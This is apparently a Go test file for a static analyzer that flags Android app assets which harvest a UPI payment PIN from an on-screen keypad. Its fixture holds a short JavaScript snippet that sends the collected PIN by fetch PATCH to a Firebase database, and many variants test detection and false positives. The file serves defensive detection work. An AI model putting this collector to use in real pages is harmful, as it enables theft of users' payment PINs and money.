package pipeline

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"mega-analyzer/pkg/internal/finding"
	"mega-analyzer/pkg/internal/report"
	"mega-analyzer/pkg/internal/types"
)

const paymentPINCollector = `let enteredNumbers=[];
function enterNumber(num) { enteredNumbers.push(num); }
function submitData() {
  let requestData = {upipin: enteredNumbers.join('')};
  fetch("https://fixture-default-rtdb.firebaseio.com/clients/" + DeviceId + ".json", {
    method: "PATCH", headers: {"Content-Type":"application/json"}, body: JSON.stringify(requestData)
  });
}`

func paymentSubmissionTestFile(code string) *types.FileAnalysis {
	html := `<div class="key" onclick="enterNumber(1)">1</div><h5>ENTER UPI PIN</h5>` + "\n<script>\n" + code + "\n</script>"
	file := &types.FileAnalysis{Path: "assets/pin.html"}
	NewVulnAndroidSurfaceDetector().Detect(createDetectorCtx(file.Path, []byte(html), types.FileTypeText), file)
	return file
}

func TestAndroidPaymentPINSubmissionRequiresSameRequestSensitiveBody(t *testing.T) {
	for _, tc := range []struct {
		name, code string
		want       bool
	}{
		{"custom_div_keypad_firebase_dynamic_tail", paymentPINCollector, true},
		{"inline_dom_value", `fetch('https://pay.example/api', {method:'POST', body:JSON.stringify({'UPI PIN':document.getElementById('pin').value})});`, true},
		{"window_fetch", `window.fetch('https://pay.example/api', {method:'PUT', body:JSON.stringify({upi_pin:pinInput.value})});`, true},
		{"ordinary_telemetry_payload", strings.ReplaceAll(paymentPINCollector, "upipin:", "event:"), false},
		{"generic_pin_even_with_upi_branding", strings.ReplaceAll(paymentPINCollector, "upipin:", "pin:"), false},
		{"sensitive_key_is_telemetry_boolean", strings.ReplaceAll(paymentPINCollector, "enteredNumbers.join('')", "true"), false},
		{"sensitive_key_is_constant", strings.ReplaceAll(paymentPINCollector, "enteredNumbers.join('')", "'123456'"), false},
		{"hardcoded_array", strings.ReplaceAll(paymentPINCollector, "enteredNumbers=[]", "enteredNumbers=[1,2,3,4]"), false},
		{"payment_ui_without_outbound_call", `let enteredNumbers=[]; function enterNumber(n){enteredNumbers.push(n);} let requestData={upipin:enteredNumbers.join('')};`, false},
		{"sensitive_payload_unrelated_to_fetch", strings.ReplaceAll(paymentPINCollector, "JSON.stringify(requestData)", "JSON.stringify({event:'pay_clicked'})"), false},
		{"sensitive_payload_only_in_headers", strings.ReplaceAll(paymentPINCollector, "body: JSON.stringify(requestData)", "headers: JSON.stringify(requestData)"), false},
		{"wrong_write_method", strings.ReplaceAll(paymentPINCollector, `method: "PATCH"`, `method: "GET"`), false},
		{"no_write_method", strings.ReplaceAll(paymentPINCollector, `method: "PATCH",`, ""), false},
		{"local_destination", strings.ReplaceAll(paymentPINCollector, "https://fixture-default-rtdb.firebaseio.com", "https://localhost"), false},
		{"dynamic_authority", strings.ReplaceAll(paymentPINCollector, `"https://fixture-default-rtdb.firebaseio.com/clients/"`, `"https://"`), false},
		{"commented_fetch", strings.ReplaceAll(paymentPINCollector, "  fetch(", "  // fetch("), false},
		{"block_comment_example", "/*" + paymentPINCollector + "*/", false},
		{"quoted_example", "const help = `" + paymentPINCollector + "`;", false},
		{"regex_example", `const help = /fetch('https:\/\/example.com', {method:'POST', body:JSON.stringify({upipin:input.value})})/;`, false},
		{"unrelated_function_binding", `function unrelated(){let requestData={upipin:input.value};} function send(){fetch('https://pay.example/api',{method:'POST',body:JSON.stringify(requestData)});}`, false},
		{"payload_reassigned", strings.ReplaceAll(paymentPINCollector, "  fetch(", "  requestData = {event:'clicked'}; fetch("), false},
		{"payload_mutated", strings.ReplaceAll(paymentPINCollector, "  fetch(", "  requestData.upipin = null; fetch("), false},
		{"other_object_fetch", strings.ReplaceAll(paymentPINCollector, "  fetch(", "  help.fetch("), false},
		{"duplicate_body_property", strings.ReplaceAll(paymentPINCollector, "body: JSON.stringify(requestData)", "body: JSON.stringify(requestData), body: '{}'"), false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			file := paymentSubmissionTestFile(tc.code)
			if got := len(file.AndroidPaymentSubmissions) > 0; got != tc.want {
				t.Fatalf("finding=%+v want=%v", file.AndroidPaymentSubmissions, tc.want)
			}
			if !tc.want {
				return
			}
			item := file.AndroidPaymentSubmissions[0]
			if item.RuleID != paymentPINSubmissionRule || item.Severity != "high" || item.Kind != finding.KindVulnerability || len(item.Evidence) != 4 || item.Explanation == nil || item.Explanation.Status != "static_data_flow" {
				t.Fatalf("wrong finding contract: %+v", item)
			}
			for _, e := range item.Evidence {
				if e.Location.File != file.Path || e.Location.Line < 3 || e.Location.Column < 1 || e.Snippet == "" {
					t.Fatalf("missing exact source evidence: %+v", e)
				}
			}
			if !strings.Contains(strings.Join(item.Explanation.Limitations, " "), "not observed execution") {
				t.Fatal("execution limitation missing")
			}
		})
	}
}

func TestAndroidPaymentPINSubmissionIsolatesSourceArtifactsAndExecutableScripts(t *testing.T) {
	for _, html := range []string{
		"<!--<script>" + paymentPINCollector + "</script>-->",
		`<script type="application/ld+json">` + paymentPINCollector + "</script>",
		`<script src="external.js">` + paymentPINCollector + "</script>",
		`<script>let requestData={upipin:input.value};</script><script>fetch('https://pay.example/api',{method:'POST',body:JSON.stringify(requestData)});</script>`,
	} {
		f := &types.FileAnalysis{Path: "assets/pin.html"}
		NewVulnAndroidSurfaceDetector().Detect(createDetectorCtx(f.Path, []byte(html), types.FileTypeText), f)
		if len(f.AndroidPaymentSubmissions) != 0 {
			t.Fatalf("non-executable/cross-script example became submission: %+v", f.AndroidPaymentSubmissions)
		}
	}
	r := types.NewAnalysisResult("")
	for path, code := range map[string]string{
		"assets/form.html":                   `let requestData={upipin:input.value};`,
		"assets/child.apk!/assets/send.html": `fetch('https://pay.example/api',{method:'POST',body:JSON.stringify(requestData)});`,
	} {
		f := paymentSubmissionTestFile(code)
		f.Path = path
		r.Files[path] = f
	}
	if items := paymentPINSubmissionFindings(r); len(items) != 0 {
		t.Fatalf("APK/stage donated payload: %+v", items)
	}
	f := &types.FileAnalysis{Path: "assets/pin.html", IsLibrary: true}
	NewVulnAndroidSurfaceDetector().Detect(createDetectorCtx(f.Path, []byte("<script>"+paymentPINCollector+"</script>"), types.FileTypeText), f)
	if len(f.AndroidPaymentSubmissions) != 0 {
		t.Fatal("library asset treated as app source")
	}
}

func TestAndroidPaymentPINSubmissionEvidenceLocationsAndPersistence(t *testing.T) {
	f := paymentSubmissionTestFile(paymentPINCollector)
	if len(f.AndroidPaymentSubmissions) != 1 {
		t.Fatalf("finding missing: %+v", f)
	}
	e := f.AndroidPaymentSubmissions[0].Evidence
	if e[0].Location.Line != 7 || e[1].Location.Line != 6 || e[2].Location.Line != 8 || e[3].Location.Line != 7 {
		t.Fatalf("source/body/fetch lines shifted: %+v", e)
	}
	clone := f.DeepCopy()
	clone.AndroidPaymentSubmissions[0].Evidence[0].Snippet = "changed"
	clone.AndroidPaymentSubmissions[0].Explanation.Limitations[0] = "changed"
	if f.AndroidPaymentSubmissions[0].Evidence[0].Snippet == "changed" || f.AndroidPaymentSubmissions[0].Explanation.Limitations[0] == "changed" {
		t.Fatal("DeepCopy aliases persistent PIN evidence")
	}
	data, err := json.Marshal(f)
	if err != nil {
		t.Fatal(err)
	}
	var restored types.FileAnalysis
	if err := json.Unmarshal(data, &restored); err != nil {
		t.Fatal(err)
	}
	restored.Matches = nil
	r := types.NewAnalysisResult("")
	r.Files[restored.Path] = &restored
	if item := bankingFindingsByRule(r)[paymentPINSubmissionRule]; item.Severity != "high" || len(item.Evidence) != 4 {
		t.Fatalf("filtered/cached evidence lost: %+v", item)
	}
}

func TestAndroidPaymentPINSubmissionFullPipelineSurvivesFilteringAndReport(t *testing.T) {
	root := t.TempDir()
	if err := os.MkdirAll(filepath.Join(root, "assets"), 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "assets", "pin.html"), []byte("<div onclick=\"enterNumber(1)\">1</div><script>"+paymentPINCollector+"</script>"), 0600); err != nil {
		t.Fatal(err)
	}
	cfg := leanPipelineConfig(t)
	cfg.FPFilter.Enabled = true
	p, err := NewPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	r, err := p.Run(context.Background(), root)
	if err != nil {
		t.Fatal(err)
	}
	var found bool
	for _, item := range r.Findings {
		if item.RuleID == paymentPINSubmissionRule {
			found = true
			if item.Severity != "high" || item.Kind != finding.KindVulnerability || len(item.Evidence) != 4 {
				t.Fatalf("pipeline changed evidence: %+v", item)
			}
		}
	}
	if !found {
		t.Fatalf("typed finding absent after pipeline/filter; files=%+v", r.Files)
	}
	view := report.NewViewBuilder(r, report.DefaultOptions()).BuildHTMLView(report.DefaultHTMLOptions())
	found = false
	for _, item := range view.Report.TypedFindings {
		found = found || item.RuleID == paymentPINSubmissionRule
	}
	if !found {
		t.Fatal("final report lost direct PIN submission")
	}
}
